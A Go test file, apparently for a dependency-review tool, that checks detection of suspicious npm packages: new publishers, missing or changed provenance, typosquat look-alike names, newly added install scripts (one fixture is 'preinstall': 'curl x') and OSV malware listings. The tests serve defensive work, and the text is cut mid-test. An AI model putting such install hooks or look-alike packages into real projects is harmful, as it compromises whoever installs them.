package jobs

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"net/url"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/MorganKryze/sealift/internal/osv"
	"github.com/MorganKryze/sealift/internal/policy"
	"github.com/MorganKryze/sealift/internal/popular"
	"github.com/MorganKryze/sealift/internal/store"
	"github.com/MorganKryze/sealift/npm"
	"github.com/MorganKryze/sealift/rank"
)

var signalsNow = time.Date(2026, 12, 3, 10, 0, 0, 0, time.UTC)

// ver is one version of a fake packument; attested names the repository
// its provenance says, empty for none.
type ver struct {
	v, at, by string
	scripts   map[string]string
	attested  string
}

// signalPackument writes a packument in the registry's shape: _npmUser, scripts,
// dist.attestations and time, as registry.npmjs.org served them for
// sigstore on 2026-12-03, other fields dropped.
func signalPackument(name string, vs ...ver) string {
	versions, times := map[string]any{}, map[string]string{}
	for _, v := range vs {
		dist := map[string]any{"integrity": "sha512-AAAA"}
		if v.attested != "" {
			dist["attestations"] = map[string]any{"url": "https://elsewhere.example/att", "provenance": map[string]string{"predicateType": "https://slsa.dev/provenance/v1"}}
		}
		versions[v.v] = map[string]any{"version": v.v, "_npmUser": map[string]string{"name": v.by}, "scripts": v.scripts, "dist": dist}
		times[v.v] = v.at
	}
	b, _ := json.Marshal(map[string]any{"name": name, "versions": versions, "time": times})
	return string(b)
}

// attestationOf is a provenance whose subject is name@version and whose
// workflow names repo.
func attestationOf(name, version, repo string) string {
	statement := fmt.Sprintf(`{"subject":[{"name":%q}],"predicate":{"buildDefinition":{"externalParameters":{"workflow":{"repository":%q,"path":".github/workflows/release.yml","ref":"refs/heads/main"}}}}}`,
		"pkg:npm/"+strings.Replace(name, "@", "%40", 1)+"@"+version, repo)
	return fmt.Sprintf(`{"attestations":[{"predicateType":"https://slsa.dev/provenance/v1","bundle":{"verificationMaterial":{"tlogEntries":[{"logIndex":"42"}]},"dsseEnvelope":{"payload":%q}}}]}`,
		base64.StdEncoding.EncodeToString([]byte(statement)))
}

// signalRegistry serves packuments by name and the attestations their
// versions name, counting requests and the most in flight at once.
type signalRegistry struct {
	*httptest.Server
	mu               sync.Mutex
	paths            []string
	inFlight, most   atomic.Int32
	delay            time.Duration
	fail             map[string]int // status by path
	stall            bool
	packs            map[string]string
	attestationRepos map[string]string // name@version to repository
}

func newSignalRegistry(t *testing.T, packs ...string) *signalRegistry {
	t.Helper()
	f := &signalRegistry{packs: map[string]string{}, fail: map[string]int{}, attestationRepos: map[string]string{}}
	for _, p := range packs {
		var doc struct {
			Name     string `json:"name"`
			Versions map[string]struct {
				Dist struct {
					Attestations json.RawMessage `json:"attestations"`
				} `json:"dist"`
			} `json:"versions"`
		}
		if err := json.Unmarshal([]byte(p), &doc); err != nil {
			t.Fatal(err)
		}
		f.packs[doc.Name] = p
	}
	f.Server = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		now := f.inFlight.Add(1)
		defer f.inFlight.Add(-1)
		for {
			most := f.most.Load()
			if now <= most || f.most.CompareAndSwap(most, now) {
				break
			}
		}
		path, _ := url.PathUnescape(r.URL.EscapedPath())
		f.mu.Lock()
		f.paths = append(f.paths, path)
		f.mu.Unlock()
		if f.stall {
			<-r.Context().Done()
			return
		}
		time.Sleep(f.delay)
		if code, ok := f.fail[path]; ok {
			w.WriteHeader(code)
			return
		}
		if key, ok := strings.CutPrefix(path, "/-/npm/v1/attestations/"); ok {
			repo, ok := f.attestationRepos[key]
			if !ok {
				http.NotFound(w, r)
				return
			}
			at := strings.LastIndex(key, "@")
			fmt.Fprint(w, attestationOf(key[:at], key[at+1:], repo))
			return
		}
		p, ok := f.packs[strings.TrimPrefix(path, "/")]
		if !ok {
			http.NotFound(w, r)
			return
		}
		fmt.Fprint(w, p)
	}))
	t.Cleanup(f.Close)
	return f
}

func (f *signalRegistry) asked() []string {
	f.mu.Lock()
	defer f.mu.Unlock()
	return slices.Clone(f.paths)
}

// fakeMalware answers OSV's querybatch with the MAL- ids listed by
// name@version, comma-separated, and each entry, withdrawn when its id is in withdrawn.
func fakeMalware(t *testing.T, listed map[string]string, withdrawn map[string]bool, asked *[]string) *httptest.Server {
	t.Helper()
	var mu sync.Mutex
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Method == http.MethodGet {
			id := strings.TrimPrefix(r.URL.Path, "/v1/vulns/")
			extra := ""
			if withdrawn[id] {
				extra = `,"withdrawn":"2025-02-01T00:00:00Z"`
			}
			fmt.Fprintf(w, `{"id":%q,"summary":"Malicious code in a package (npm)","published":"2025-01-02T03:04:05Z","modified":"2025-01-03T00:00:00Z"%s}`, id, extra)
			return
		}
		var body struct {
			Queries []struct {
				Package struct{ Name string } `json:"package"`
				Version string                `json:"version"`
			} `json:"queries"`
		}
		_ = json.NewDecoder(r.Body).Decode(&body)
		var results []string
		for _, q := range body.Queries {
			key := q.Package.Name + "@" + q.Version
			mu.Lock()
			if asked != nil {
				*asked = append(*asked, key)
			}
			mu.Unlock()
			if ids, ok := listed[key]; ok {
				var vulns []string
				for _, id := range strings.Split(ids, ",") {
					vulns = append(vulns, fmt.Sprintf(`{"id":%q}`, id))
				}
				results = append(results, `{"vulns":[`+strings.Join(vulns, ",")+`]}`)
			} else {
				results = append(results, `{}`)
			}
		}
		fmt.Fprintf(w, `{"results":[%s]}`, strings.Join(results, ","))
	}))
	t.Cleanup(srv.Close)
	return srv
}

func signalRun(reg *signalRegistry, osvURL string, project ...string) (*run, []npm.LockPackage) {
	a := &Analysis{
		Registry: &npm.Client{Registry: reg.URL, Attempts: 1, Backoff: func(int) time.Duration { return 0 }},
		OSV:      &osv.Client{URL: osvURL},
		Settings: store.Settings{ResolveParallelism: 2},
		Review:   policy.DefaultReview(),
		Project:  store.Project{Name: "shop"},
		now:      func() time.Time { return signalsNow },
	}
	return &run{stepLog: stepLog{ctx: context.Background(), emit: func(Event) {}}, a: a, result: &Result{}}, lockPkgs(project...)
}

func lockPkgs(keys ...string) []npm.LockPackage {
	var out []npm.LockPackage
	for _, k := range keys {
		at := strings.LastIndex(k, "@")
		out = append(out, npm.LockPackage{Name: k[:at], Version: k[at+1:]})
	}
	return out
}

func tree(keys ...string) []candidateOutcome {
	return []candidateOutcome{{pkgs: lockPkgs(keys...)}}
}

// readOne reads the signals of the tree keys against the packuments and
// returns the signalled package named name.
func readOne(t *testing.T, r *run, project []npm.LockPackage, keys []string, name string) *Signalled {
	t.Helper()
	if err := r.stepReadSignals(project, tree(keys...)); err != nil {
		t.Fatal(err)
	}
	for i := range r.result.Signals {
		if r.result.Signals[i].Name == name {
			return &r.result.Signals[i]
		}
	}
	return nil
}

func kinds(s *Signalled) []SignalKind {
	if s == nil {
		return nil
	}
	var out []SignalKind
	for _, sig := range s.Signals {
		out = append(out, sig.Kind)
	}
	return out
}

func signalOf(s *Signalled, kind SignalKind) *PackageSignal {
	if s == nil {
		return nil
	}
	for i := range s.Signals {
		if s.Signals[i].Kind == kind {
			return &s.Signals[i]
		}
	}
	return nil
}

func noOSV(t *testing.T) string { return fakeMalware(t, nil, nil, nil).URL }

// quietOSV is an OSV client whose list names nothing.
func quietOSV(t *testing.T) *osv.Client { return &osv.Client{URL: noOSV(t)} }

func old(v, by string) ver { return ver{v: v, at: "2020-01-0" + v[:1] + "T00:00:00.000Z", by: by} }

func TestReadSignalsReadsOnlyThePackagesTheProjectDidNotHold(t *testing.T) {
	reg := newSignalRegistry(t,
		signalPackument("held", old("1.0.0", "alice"), old("2.0.0", "alice")),
		signalPackument("brought", old("1.0.0", "alice"), old("2.0.0", "alice"), old("3.0.0", "alice")))
	var asked []string
	r, project := signalRun(reg, fakeMalware(t, nil, nil, &asked).URL, "held@1.0.0", "brought@1.0.0")
	if err := r.stepReadSignals(project, tree("held@1.0.0", "brought@2.0.0")); err != nil {
		t.Fatal(err)
	}
	if got := reg.asked(); !slices.Equal(got, []string{"/brought"}) {
		t.Errorf("registry asked %q, want only the package the project did not hold", got)
	}
	// OSV is asked about every package a tree holds, a held one included:
	// a version listed after it crossed must still block.
	slices.Sort(asked)
	if !slices.Equal(asked, []string{"brought@1.0.0", "brought@2.0.0", "held@1.0.0"}) {
		t.Errorf("OSV asked about %q, want every package the trees hold", asked)
	}
	if got := entering(project, lockPkgs("held@1.0.0", "brought@2.0.0", "brought@2.0.0", "a@1.0.0")); !slices.Equal(got, []string{"a@1.0.0", "brought@2.0.0"}) {
		t.Errorf("entering = %q", got)
	}
}

func TestReadSignalsNamesAPublisherNoEarlierVersionHad(t *testing.T) {
	reg := newSignalRegistry(t, signalPackument("pkg", old("1.0.0", "alice"), old("2.0.0", "alice"), old("3.0.0", "mallory")))
	r, project := signalRun(reg, noOSV(t))
	s := signalOf(readOne(t, r, project, []string{"pkg@3.0.0"}, "pkg"), NewPublisher)
	if s == nil {
		t.Fatal("no New publisher for a version by an account no earlier version had")
	}
	want := Facts{Publisher: "mallory", Published: "2020-01-03T00:00:00Z", EarlierCount: 1,
		Earlier: []Run{{From: "1.0.0", To: "2.0.0", Count: 2, FirstDate: "2020-01-01", LastDate: "2020-01-02", Publisher: "alice"}}}
	if got, _ := json.Marshal(s.Facts); string(got) != string(must(json.Marshal(want))) {
		t.Errorf("facts = %s, want %s", got, must(json.Marshal(want)))
	}
}

func must(b []byte, err error) []byte {
	if err != nil {
		panic(err)
	}
	return b
}

func TestReadSignalsFoldsTheEarlierPublishersIntoRuns(t *testing.T) {
	var vs []ver
	start := time.Date(2020, 1, 1, 0, 0, 0, 0, time.UTC)
	for i := range 50 {
		vs = append(vs, ver{v: fmt.Sprintf("1.%d.0", i), at: start.AddDate(0, 0, i).Format(time.RFC3339), by: []string{"alice", "bob"}[i%2]})
	}
	vs = append(vs, ver{v: "2.0.0", at: "2021-01-01T00:00:00Z", by: "mallory"})
	reg := newSignalRegistry(t, signalPackument("pkg", vs...))
	r, project := signalRun(reg, noOSV(t))
	s := signalOf(readOne(t, r, project, []string{"pkg@2.0.0"}, "pkg"), NewPublisher)
	if s == nil {
		t.Fatal("no New publisher")
	}
	if s.Facts.EarlierCount != 50 || len(s.Facts.Earlier) != 20 || s.Facts.Earlier[19].To != "1.49.0" || s.Facts.Earlier[0].From != "1.30.0" {
		t.Errorf("runs = %d kept of %d, first %+v; want the newest 20 of 50", len(s.Facts.Earlier), s.Facts.EarlierCount, s.Facts.Earlier[0])
	}
}

func TestReadSignalsSaysNothingWhenThePublisherPublishedAnEarlierVersion(t *testing.T) {
	reg := newSignalRegistry(t, signalPackument("pkg", old("1.0.0", "alice"), old("2.0.0", "bob"), old("3.0.0", "alice"), old("4.0.0", "alice")))
	r, project := signalRun(reg, noOSV(t))
	if s := readOne(t, r, project, []string{"pkg@3.0.0"}, "pkg"); s != nil {
		t.Errorf("signals = %v, want none for a publisher of an earlier version", kinds(s))
	}
}

func attestedPackument(beforeRepo, thisRepo string) string {
	a, b := old("1.0.0", "alice"), old("2.0.0", "alice")
	a.attested, b.attested = beforeRepo, thisRepo
	return signalPackument("pkg", ver{v: "0.1.0", at: "2019-12-31T00:00:00.000Z", by: "alice"}, a, b, old("3.0.0", "alice"))
}

func TestReadSignalsNamesProvenanceGoneWhenTheVersionBeforeCarriedAnAttestation(t *testing.T) {
	reg := newSignalRegistry(t, attestedPackument("https://github.com/a/pkg", ""))
	reg.attestationRepos["pkg@1.0.0"] = "https://github.com/a/pkg"
	r, project := signalRun(reg, noOSV(t))
	s := signalOf(readOne(t, r, project, []string{"pkg@2.0.0"}, "pkg"), ProvenanceGone)
	if s == nil || s.Facts.Attested == nil || *s.Facts.Attested || s.Facts.Before == nil {
		t.Fatalf("signal = %+v, want Provenance gone with no attestation on this version", s)
	}
	if b := s.Facts.Before; b.Version != "1.0.0" || b.Repository != "https://github.com/a/pkg" || b.LogIndex != 42 || len(b.Statement) != 64 || b.Published != "2020-01-01T00:00:00Z" {
		t.Errorf("before = %+v, want 1.0.0's repository, log entry, statement digest and date", b)
	}
}

func TestReadSignalsNamesAnotherRepositoryThanTheVersionBefore(t *testing.T) {
	reg := newSignalRegistry(t, attestedPackument("https://github.com/a/pkg", "https://github.com/evil/pkg"))
	reg.attestationRepos["pkg@1.0.0"] = "https://github.com/a/pkg"
	reg.attestationRepos["pkg@2.0.0"] = "https://github.com/evil/pkg"
	r, project := signalRun(reg, noOSV(t))
	s := signalOf(readOne(t, r, project, []string{"pkg@2.0.0"}, "pkg"), ProvenanceGone)
	if s == nil || s.Facts.Attested == nil || !*s.Facts.Attested || s.Facts.Repository != "https://github.com/evil/pkg" || s.Facts.Before.Repository != "https://github.com/a/pkg" {
		t.Fatalf("signal = %+v, want both repositories named", s)
	}
}

func TestReadSignalsRecordsAnUnreadStatementAsNotReadAndRaisesNothing(t *testing.T) {
	reg := newSignalRegistry(t, attestedPackument("https://github.com/a/pkg", "https://github.com/evil/pkg"))
	reg.attestationRepos["pkg@2.0.0"] = "https://github.com/evil/pkg"
	reg.fail["/-/npm/v1/attestations/pkg@1.0.0"] = http.StatusInternalServerError
	r, project := signalRun(reg, noOSV(t))
	s := readOne(t, r, project, []string{"pkg@2.0.0"}, "pkg")
	if s == nil || len(s.Signals) != 0 || !slices.Equal(s.NotRead, []string{"attestation of 1.0.0"}) {
		t.Errorf("signalled = %+v, want no signal and the statement recorded as not read", s)
	}
}

func TestReadSignalsNamesALookAlikeOfANameTheProjectHolds(t *testing.T) {
	reg := newSignalRegistry(t, signalPackument("reactdom", old("1.0.0", "alice"), old("2.0.0", "alice"), old("3.0.0", "alice")))
	r, project := signalRun(reg, noOSV(t), "react-dom@18.0.0")
	s := signalOf(readOne(t, r, project, []string{"reactdom@3.0.0"}, "reactdom"), LookAlike)
	if s == nil || s.Facts.Like != "react-dom" || s.Facts.Rule != "same once - . and _ are ignored" || s.Source.Kind != "project" || s.Source.Project != "shop" {
		t.Errorf("signal = %+v, want react-dom named from the project with the rule", s)
	}
}

func TestReadSignalsNamesALookAlikeOfAPopularNameOnlyOnANewPackage(t *testing.T) {
	list := popular.Of(store.NPM)
	name := list.Names[0].Name + "x"
	if _, _, ok := list.Near(name); !ok {
		t.Fatalf("%s is not one edit from a popular name", name)
	}
	fresh := newSignalRegistry(t, signalPackument(name, ver{v: "1.0.0", at: "2026-11-30T00:00:00Z", by: "eve"}))
	r, project := signalRun(fresh, noOSV(t))
	s := signalOf(readOne(t, r, project, []string{name + "@1.0.0"}, name), LookAlike)
	if s == nil || s.Facts.Like != list.Names[0].Name || s.Facts.Edits != 1 || s.Facts.Rank != 1 || s.Facts.Downloads != 0 || s.Source.List != list.Version() {
		t.Errorf("signal = %+v, want the popular name, one edit, its rank and the list's version", s)
	}
	settled := newSignalRegistry(t, signalPackument(name, old("1.0.0", "eve"), old("2.0.0", "eve"), old("3.0.0", "eve")))
	r, project = signalRun(settled, noOSV(t))
	if s := readOne(t, r, project, []string{name + "@3.0.0"}, name); s != nil {
		t.Errorf("signals = %v, want no look-alike on a package that is not new", kinds(s))
	}
}

func TestReadSignalsNamesANewPackageByItsFirstDateAndItsCount(t *testing.T) {
	reg := newSignalRegistry(t, signalPackument("fresh-thing", ver{v: "1.0.0", at: "2026-11-20T08:30:00.123Z", by: "eve"}, ver{v: "1.0.1", at: "2026-11-21T00:00:00Z", by: "eve"}))
	r, project := signalRun(reg, noOSV(t))
	s := signalOf(readOne(t, r, project, []string{"fresh-thing@1.0.1"}, "fresh-thing"), NewPackage)
	if s == nil || s.Facts.Created != "2026-11-20T08:30:00Z" || s.Facts.Versions != 2 {
		t.Errorf("signal = %+v, want the first version's date and 2 versions", s)
	}
}

func TestReadSignalsTurnsAHalfOfTheNewPackageRuleOffAt0(t *testing.T) {
	young := signalPackument("young-thing", ver{v: "1.0.0", at: "2026-11-30T00:00:00Z", by: "eve"}, ver{v: "1.0.1", at: "2026-11-30T01:00:00Z", by: "eve"},
		ver{v: "1.0.2", at: "2026-11-30T02:00:00Z", by: "eve"}, ver{v: "1.0.3", at: "2026-11-30T03:00:00Z", by: "eve"})
	few := signalPackument("few-thing", old("1.0.0", "eve"))
	for _, c := range []struct {
		name, pack, key string
		rule            policy.NewPackage
		want            bool
	}{
		{"days off", young, "young-thing@1.0.3", policy.NewPackage{Days: 0, Versions: 3}, false},
		{"days on", young, "young-thing@1.0.3", policy.NewPackage{Days: 30, Versions: 3}, true},
		{"versions off", few, "few-thing@1.0.0", policy.NewPackage{Days: 30, Versions: 0}, false},
		{"versions on", few, "few-thing@1.0.0", policy.NewPackage{Days: 30, Versions: 3}, true},
	} {
		t.Run(c.name, func(t *testing.T) {
			r, project := signalRun(newSignalRegistry(t, c.pack), noOSV(t))
			r.a.Review.NewPackage = c.rule
			name := c.key[:strings.LastIndex(c.key, "@")]
			if got := signalOf(readOne(t, r, project, []string{c.key}, name), NewPackage) != nil; got != c.want {
				t.Errorf("New package = %v, want %v", got, c.want)
			}
		})
	}
}

func TestReadSignalsNamesAnInstallScriptTheVersionBeforeDidNotDeclare(t *testing.T) {
	b := old("2.0.0", "alice")
	b.scripts = map[string]string{"postinstall": "node setup.js " + strings.Repeat("x", 300), "test": "jest"}
	reg := newSignalRegistry(t, signalPackument("pkg", old("1.0.0", "alice"), b, old("3.0.0", "alice")))
	r, project := signalRun(reg, noOSV(t))
	s := signalOf(readOne(t, r, project, []string{"pkg@2.0.0"}, "pkg"), InstallScript)
	if s == nil || s.Facts.Script != "postinstall" || s.Facts.Previous != "1.0.0" || len(s.Facts.Command) != 200 || !strings.HasPrefix(s.Facts.Command, "node setup.js") {
		t.Errorf("signal = %+v, want postinstall, its command cut to 200 characters and 1.0.0", s)
	}
}

func TestReadSignalsSaysNothingOfAScriptBothVersionsDeclare(t *testing.T) {
	a, b := old("1.0.0", "alice"), old("2.0.0", "alice")
	a.scripts = map[string]string{"install": "node-gyp rebuild"}
	b.scripts = map[string]string{"install": "node-gyp rebuild --release"}
	reg := newSignalRegistry(t, signalPackument("pkg", a, b, old("3.0.0", "alice")))
	r, project := signalRun(reg, noOSV(t), "pkg@1.0.0")
	if s := readOne(t, r, project, []string{"pkg@2.0.0"}, "pkg"); s != nil {
		t.Errorf("signals = %v, want none for a script both versions declare", kinds(s))
	}
}

func TestReadSignalsRecordsTheDayAndTheHostOfEverySignal(t *testing.T) {
	b := old("2.0.0", "mallory")
	b.scripts = map[string]string{"preinstall": "curl x"}
	reg := newSignalRegistry(t, signalPackument("pkg", old("1.0.0", "alice"), b, old("3.0.0", "alice")))
	osvURL := noOSV(t)
	r, project := signalRun(reg, osvURL)
	s := readOne(t, r, project, []string{"pkg@2.0.0"}, "pkg")
	host := strings.TrimPrefix(reg.URL, "http://")
	if s == nil || len(s.Signals) != 2 {
		t.Fatalf("signalled = %+v, want New publisher and Install script", s)
	}
	for _, sig := range s.Signals {
		if sig.Seen != "2026-12-03" || sig.Source.Kind != "registry" || sig.Source.Host != host {
			t.Errorf("%s seen %q from %+v, want 2026-12-03 from %s", sig.Kind, sig.Seen, sig.Source, host)
		}
	}
	c := r.result.SignalsChecked
	if c == nil || c.Day != "2026-12-03" || c.Registry != host || c.OSV != strings.TrimPrefix(osvURL, "http://") || !slices.Equal(c.Lists, []string{popular.Of(store.NPM).Version()}) {
		t.Errorf("checked = %+v, want the day, both hosts and the list's version", c)
	}
}

func TestReadSignalsStoresDatesAsUTCDaysAndInstantsNeverAnAge(t *testing.T) {
	reg := newSignalRegistry(t, signalPackument("pkg", ver{v: "1.0.0", at: "2026-11-01T23:30:00+02:00", by: "alice"}, ver{v: "2.0.0", at: "2026-11-25T01:00:00.5+02:00", by: "mallory"}))
	r, project := signalRun(reg, noOSV(t))
	s := readOne(t, r, project, []string{"pkg@2.0.0"}, "pkg")
	if s == nil || s.Published != "2026-11-24T23:00:00Z" || !slices.Equal(s.Dates, []string{"2026-11-01"}) {
		t.Fatalf("signalled = %+v, want UTC instants and days", s)
	}
	raw := string(must(json.Marshal(r.result)))
	day, instantRE := regexp.MustCompile(`^\d{4}-\d{2}-\d{2}$`), regexp.MustCompile(`^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}Z$`)
	var walk func(string, any)
	walk = func(key string, v any) {
		switch v := v.(type) {
		case map[string]any:
			for k, x := range v {
				walk(k, x)
			}
		case []any:
			for _, x := range v {
				walk(key, x)
			}
		case string:
			switch key {
			case "seen", "firstDate", "lastDate", "dates", "day":
				if !day.MatchString(v) {
					t.Errorf("%s = %q, want a UTC day", key, v)
				}
			case "published", "created":
				if !instantRE.MatchString(v) {
					t.Errorf("%s = %q, want an RFC 3339 instant in UTC", key, v)
				}
			}
		}
	}
	var doc any
	_ = json.Unmarshal([]byte(raw), &doc)
	walk("", doc)
	if regexp.MustCompile(`(?i)"age[a-z]*"\s*:|\bago\b|"days"\s*:`).MatchString(raw) {
		t.Errorf("result holds an age: %s", raw)
	}
}

func TestOrderSignalledOrdersBySignalCountThenKindThenTheNewest(t *testing.T) {
	sig := func(ks ...SignalKind) []PackageSignal {
		var out []PackageSignal
		for _, k := range ks {
			out = append(out, PackageSignal{Kind: k})
		}
		return out
	}
	s := []Signalled{
		{Name: "e", Published: "2026-01-01T00:00:00Z", Signals: sig(InstallScript)},
		{Name: "d", Published: "2026-02-01T00:00:00Z", Signals: sig(NewPackage)},
		{Name: "c", Published: "2026-01-01T00:00:00Z", Signals: sig(NewPackage)},
		{Name: "b", Published: "2026-01-01T00:00:00Z", Signals: sig(LookAlike, NewPackage)},
		{Name: "a", Published: "2026-01-01T00:00:00Z", Signals: sig(InstallScript)},
		{Name: "f", Published: "2025-01-01T00:00:00Z", Signals: sig(NewPublisher)},
	}
	orderSignalled(s)
	var got []string
	for _, x := range s {
		got = append(got, x.Name)
	}
	if want := []string{"b", "f", "d", "c", "a", "e"}; !slices.Equal(got, want) {
		t.Errorf("order = %q, want %q", got, want)
	}
}

func TestReadSignalsRecordsAtMost10000SignalledPackagesAndCountsTheRest(t *testing.T) {
	s := make([]Signalled, 10_003)
	kept, rest := keepSignalled(s)
	if len(kept) != 10_000 || rest != 3 {
		t.Errorf("kept %d and counted %d, want 10,000 and 3", len(kept), rest)
	}
	if kept, rest := keepSignalled(s[:10]); len(kept) != 10 || rest != 0 {
		t.Errorf("kept %d and counted %d of 10, want all and 0", len(kept), rest)
	}
}

func TestReadSignalsReadsAtMostTheResolveParallelismOfDocumentsAtOnce(t *testing.T) {
	var packs, keys []string
	for i := range 8 {
		name := fmt.Sprintf("pkg-%d", i)
		packs = append(packs, signalPackument(name, old("1.0.0", "alice"), old("2.0.0", "alice"), old("3.0.0", "alice")))
		keys = append(keys, name+"@2.0.0")
	}
	reg := newSignalRegistry(t, packs...)
	reg.delay = 20 * time.Millisecond
	r, project := signalRun(reg, noOSV(t))
	if err := r.stepReadSignals(project, tree(keys...)); err != nil {
		t.Fatal(err)
	}
	if n := reg.most.Load(); n > 2 || n < 2 {
		t.Errorf("the registry had %d requests in flight at most, want the resolve parallelism, 2", n)
	}
}

func TestReadSignalsStopsTheAnalysisWithItsCauseWhenTheRegistryDoesNotAnswer(t *testing.T) {
	reg := newSignalRegistry(t, signalPackument("pkg", old("1.0.0", "alice"), old("2.0.0", "mallory")))
	reg.fail["/pkg"] = http.StatusServiceUnavailable
	r, project := signalRun(reg, noOSV(t))
	err := r.stepReadSignals(project, tree("pkg@2.0.0"))
	if err == nil || !strings.Contains(err.Error(), "pkg") || r.result.SignalsChecked != nil || r.result.Signals != nil {
		t.Fatalf("err = %v, checked %+v; want the step stopped naming the package, nothing recorded", err, r.result.SignalsChecked)
	}
	if last := r.steps[len(r.steps)-1]; last.Name != "read-signals" || last.State != string(store.Failed) || !strings.Contains(last.Error, "503") {
		t.Errorf("step = %+v, want read-signals failed with the registry's answer", last)
	}
}

func TestReadSignalsStopsTheAnalysisWithItsCauseWhenOSVDoesNotAnswer(t *testing.T) {
	reg := newSignalRegistry(t, signalPackument("pkg", old("1.0.0", "alice"), old("2.0.0", "alice"), old("3.0.0", "alice")))
	down := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) { w.WriteHeader(http.StatusServiceUnavailable) }))
	defer down.Close()
	r, project := signalRun(reg, down.URL)
	err := r.stepReadSignals(project, tree("pkg@2.0.0"))
	if err == nil || !strings.Contains(err.Error(), "OSV") || r.result.SignalsChecked != nil {
		t.Fatalf("err = %v, checked %+v; want the step stopped naming OSV", err, r.result.SignalsChecked)
	}
	if last := r.steps[len(r.steps)-1]; last.State != string(store.Failed) || !strings.Contains(last.Error, "OSV") {
		t.Errorf("step = %+v, want read-signals failed with OSV named", last)
	}
}

func TestReadSignalsStopsTheReadAfterItsTimeWithTheCause(t *testing.T) {
	defer func(d time.Duration) { signalReadTimeout = d }(signalReadTimeout)
	signalReadTimeout = 100 * time.Millisecond
	reg := newSignalRegistry(t, signalPackument("pkg", old("1.0.0", "alice")))
	reg.stall = true
	r, project := signalRun(reg, noOSV(t))
	start := time.Now()
	err := r.stepReadSignals(project, tree("pkg@1.0.0"))
	if err == nil || !strings.Contains(err.Error(), "stopped after 100ms") || time.Since(start) > 10*time.Second {
		t.Errorf("err = %v after %s, want the read stopped after its time, naming it", err, time.Since(start))
	}
}

func TestPathOfTakesTheShortestPathFromADirectDependency(t *testing.T) {
	lock := []byte(`lockfileVersion: '9.0'
importers:
  .:
    dependencies:
      puppeteer:
        specifier: 1.0.0
        version: 1.0.0
      zed:
        specifier: 1.0.0
        version: 1.0.0
snapshots:
  puppeteer@1.0.0:
    dependencies:
      '@puppeteer/browsers': 2.0.0
  '@puppeteer/browsers@2.0.0':
    dependencies:
      tar-fs: 3.0.0(bare@1.0.0)
  zed@1.0.0:
    dependencies:
      a: 1.0.0
  a@1.0.0:
    dependencies:
      b: 1.0.0
  b@1.0.0:
    dependencies:
      tar-fs: 3.0.0(bare@1.0.0)
  tar-fs@3.0.0(bare@1.0.0): {}
`)
	direct, path := pathOf(lock, "tar-fs", "3.0.0")
	if direct || !slices.Equal(path, []string{"puppeteer", "@puppeteer/browsers"}) {
		t.Errorf("pathOf = %v, %q; want puppeteer › @puppeteer/browsers", direct, path)
	}
	if direct, path := pathOf(lock, "puppeteer", "1.0.0"); !direct || path != nil {
		t.Errorf("pathOf(puppeteer) = %v, %q; want direct", direct, path)
	}
}

func TestReadSignalsBlocksACandidateWhoseTreeHoldsAPackageOSVLists(t *testing.T) {
	reg := newSignalRegistry(t, signalPackument("evil", old("1.0.0", "alice"), old("2.0.0", "alice"), old("3.0.0", "alice")))
	r, project := signalRun(reg, fakeMalware(t, map[string]string{"evil@2.0.0": "MAL-2026-7"}, nil, nil).URL)
	if err := r.stepReadSignals(project, tree("evil@2.0.0")); err != nil {
		t.Fatal(err)
	}
	hits := r.maliciousHits(lockPkgs("left-pad@1.3.0", "evil@2.0.0"))
	if len(hits) != 1 || hits[0].Signal != rank.Malicious || !hits[0].Signal.Blocking() || !strings.Contains(hits[0].Evidence, "MAL-2026-7") || !strings.Contains(hits[0].Evidence, "evil@2.0.0") {
		t.Errorf("hits = %+v, want one blocking malicious hit naming the id and the package", hits)
	}
	if m := r.result.Malicious; len(m) != 1 || m[0].ID != "MAL-2026-7" || m[0].Published != "2025-01-02T03:04:05Z" {
		t.Errorf("malicious = %+v, want the entry with its dates", m)
	}
}

func TestReadSignalsKeepsACandidateWhoseListedEntryIsWithdrawn(t *testing.T) {
	reg := newSignalRegistry(t, signalPackument("evil", old("1.0.0", "alice"), old("2.0.0", "alice"), old("3.0.0", "alice")))
	r, project := signalRun(reg, fakeMalware(t, map[string]string{"evil@2.0.0": "MAL-2026-7"}, map[string]bool{"MAL-2026-7": true}, nil).URL)
	if err := r.stepReadSignals(project, tree("evil@2.0.0")); err != nil {
		t.Fatal(err)
	}
	if hits := r.maliciousHits(lockPkgs("evil@2.0.0")); len(hits) != 0 || r.result.Malicious != nil {
		t.Errorf("hits = %+v, malicious %+v; want none for a withdrawn entry", hits, r.result.Malicious)
	}
}

// listedFooDoc gives foo a fix in its own line, 1.1.0, and a version
// outside it, 2.0.0: with nothing listed, the first is Best and the
// second the Jump.
const listedFooDoc = `{"name":"foo","versions":{
	"1.0.0":{"version":"1.0.0"},
	"1.1.0":{"version":"1.1.0"},
	"2.0.0":{"version":"2.0.0"}
},"time":{"1.0.0":"2020-01-01T00:00:00.000Z","1.1.0":"2020-02-01T00:00:00.000Z","2.0.0":"2020-03-01T00:00:00.000Z"}}`

var fooFixedTrivy = map[string][]fakeFinding{"foo@1.0.0": {{id: "CVE-2020-1", severity: "HIGH", fixed: "1.1.0"}}}

func TestAnalysisNeverProposesACandidateWhoseTreeHoldsAPackageOSVLists(t *testing.T) {
	for _, c := range []struct {
		name       string
		listed     map[string]string
		best, jump string
	}{
		{"nothing listed", nil, "1.1.0", "2.0.0"},
		{"both candidates listed", map[string]string{"foo@1.1.0": "MAL-2026-7", "foo@2.0.0": "MAL-2026-8"}, "", ""},
	} {
		t.Run(c.name, func(t *testing.T) {
			st, proj, pending := newAnalysisProject(t, `{"name":"demo","dependencies":{"foo":"1.0.0"}}`)
			registry := registryServer(t, map[string]string{"foo": listedFooDoc})
			a := &Analysis{
				Store:    st,
				Tools:    newTestToolsManager(t, st),
				Pnpm:     &fakePnpm{},
				Trivy:    &fakeTrivy{db: fooFixedTrivy},
				Registry: &npm.Client{Registry: registry.URL, Attempts: 1, Backoff: func(int) time.Duration { return 0 }},
				OSV:      &osv.Client{URL: fakeMalware(t, c.listed, nil, nil).URL},
				Project:  proj,
				Settings: st.Settings(),
				Review:   policy.DefaultReview(),
				Dir:      pending.Path(),
				ID:       pending.ID(),
			}
